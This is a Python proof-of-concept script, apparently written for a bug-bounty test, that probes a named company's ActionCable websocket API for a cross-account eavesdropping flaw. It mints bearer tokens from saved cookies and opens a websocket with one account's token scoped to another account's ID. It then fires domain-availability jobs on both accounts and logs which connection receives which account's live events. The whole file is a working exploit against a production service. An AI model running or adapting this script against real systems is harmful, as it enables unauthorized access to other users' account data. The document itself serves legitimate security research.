#!/usr/bin/env python3
"""SAQR session4 battery 5: ActionCable cross-account eavesdrop PROOF.

Scenario:
  Conn A (mis-scoped): a@ Bearer token, ?account_id=<b@'s account>
  Conn B (control):    a@ Bearer token, ?account_id=<a@'s account>
  t=5s  b@ triggers Domain Availability Check (async job on b@'s account)
  t=15s a@ triggers the same (async job on a@'s account)
  Watch which connection receives which account's events.

If Conn A receives b@'s event payload -> cross-account live event eavesdrop.
"""
import json
import sys
import threading
import time
from pathlib import Path

import requests
import websocket

sys.path.insert(0, "/home/z/my-project/saqr-ai/scripts")
import nwra_mint  # noqa: E402

HANDLE = "xxssrf"
WSBASE = "wss://accounts.northwestregisteredagent.com/api/v3/cable"
APIBASE = "https://accounts.northwestregisteredagent.com/api/v3/client"
OUT = Path("/home/z/my-project/saqr-ai/runs/corporatetools/battery5-cable-eavesdrop.json")
A_AID = "988787f6-edbe-42f1-9b3e-334dc502e37c"
B_AID = "bca0f438-9503-4e66-a3ac-19455eb47f0b"
AH = {
    "X-HackerOne-Handle": HANDLE,
    "User-Agent": "SAQR-AI cable eavesdrop proof (handle:xxssrf)",
    "Accept": "application/json",
    "Origin": "https://accounts.northwestregisteredagent.com",
}


def token(label):
    res = nwra_mint.mint(label, f"secrets/nwra-{label}-cookies.json")
    if not res.get("ok"):
        raise SystemExit(f"mint failed {label}")
    return open(f"/tmp/{label}-nw-tok.txt").read().strip()


class Listener(threading.Thread):
    def __init__(self, tag, token_val, account_id):
        super().__init__(daemon=True)
        self.tag = tag
        self.token = token_val
        self.account_id = account_id
        self.msgs = []
        self.ws = None
        self.ready = threading.Event()
        self.stop_flag = False

    def run(self):
        try:
            ws = websocket.WebSocket(timeout=12)
            ws.connect(
                f"{WSBASE}?account_id={self.account_id}",
                header=[f"Authorization: Bearer {self.token}"],
                origin="https://accounts.northwestregisteredagent.com",
                subprotocols=["actioncable-v1-json", "actioncable-unsupported"])
            self.ws = ws
            ws.send(json.dumps({"command": "subscribe",
                                "identifier": json.dumps({"channel": "CallbackChannel"})}))
            ws.settimeout(1.0)
            deadline = time.time() + 40
            self.ready.set()
            while time.time() < deadline and not self.stop_flag:
                try:
                    raw = ws.recv()
                    try:
                        m = json.loads(raw)
                    except Exception:
                        m = {"raw": str(raw)[:300]}
                    if m.get("type") == "ping":
                        continue
                    m["_at"] = round(time.time() - T0, 1)
                    m["_conn"] = self.tag
                    self.msgs.append(m)
                except websocket.WebSocketTimeoutException:
                    continue
                except Exception:
                    break
            try:
                ws.close()
            except Exception:
                pass
        except Exception as e:
            self.msgs.append({"_conn": self.tag, "error": str(e)[:200]})
            self.ready.set()

    def stop(self):
        self.stop_flag = True


T0 = time.time()


def fire_availability(tok, domain):
    r = requests.post(
        f"{APIBASE}/domains/availability/check_availability",
        headers={**AH, "Authorization": f"Bearer {tok}",
                 "Content-Type": "application/json"},
        json={"domains": [domain], "external_check": False}, timeout=25)
    try:
        j = r.json()
    except Exception:
        j = {}
    return {"status": r.status_code, "request_id": j.get("request_id")
            or (j.get("response") or {}).get("request_id"),
            "keys": list(j.keys())[:6], "body_head": r.text[:200]}


def main():
    ta, tb = token("a"), token("b")
    dom_b = f"saqr-probe-{int(time.time())}-b.com"
    dom_a = f"saqr-probe-{int(time.time())}-a.com"

    connA = Listener("MIS-scoped(a-token,b-account)", ta, B_AID)
    connB = Listener("CTRL(a-token,a-account)", ta, A_AID)
    connA.start(); connB.start()
    connA.ready.wait(); connB.ready.wait()
    time.sleep(2)

    ev_b = fire_availability(tb, dom_b)
    print("b@ fired:", json.dumps(ev_b)[:220])
    time.sleep(10)

    ev_a = fire_availability(ta, dom_a)
    print("a@ fired:", json.dumps(ev_a)[:220])
    time.sleep(12)

    connA.stop(); connB.stop()
    connA.join(timeout=3); connB.join(timeout=3)

    out = {
        "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "handle": HANDLE,
        "scenario": {
            "connA": "a@ token + account_id=b@ (mis-scoped)",
            "connB": "a@ token + account_id=a@ (control)",
            "event_b": {"actor": "b@", "domain": dom_b, **ev_b},
            "event_a": {"actor": "a@", "domain": dom_a, **ev_a},
        },
        "connA_messages": connA.msgs,
        "connB_messages": connB.msgs,
    }
    OUT.write_text(json.dumps(out, indent=1))

    print("\n=== MIS-SCOPED CONN (a-token + b-account) received ===")
    for m in connA.msgs:
        print(json.dumps(m)[:500])
    print("\n=== CONTROL CONN (a-token + a-account) received ===")
    for m in connB.msgs:
        print(json.dumps(m)[:500])


if __name__ == "__main__":
    main()
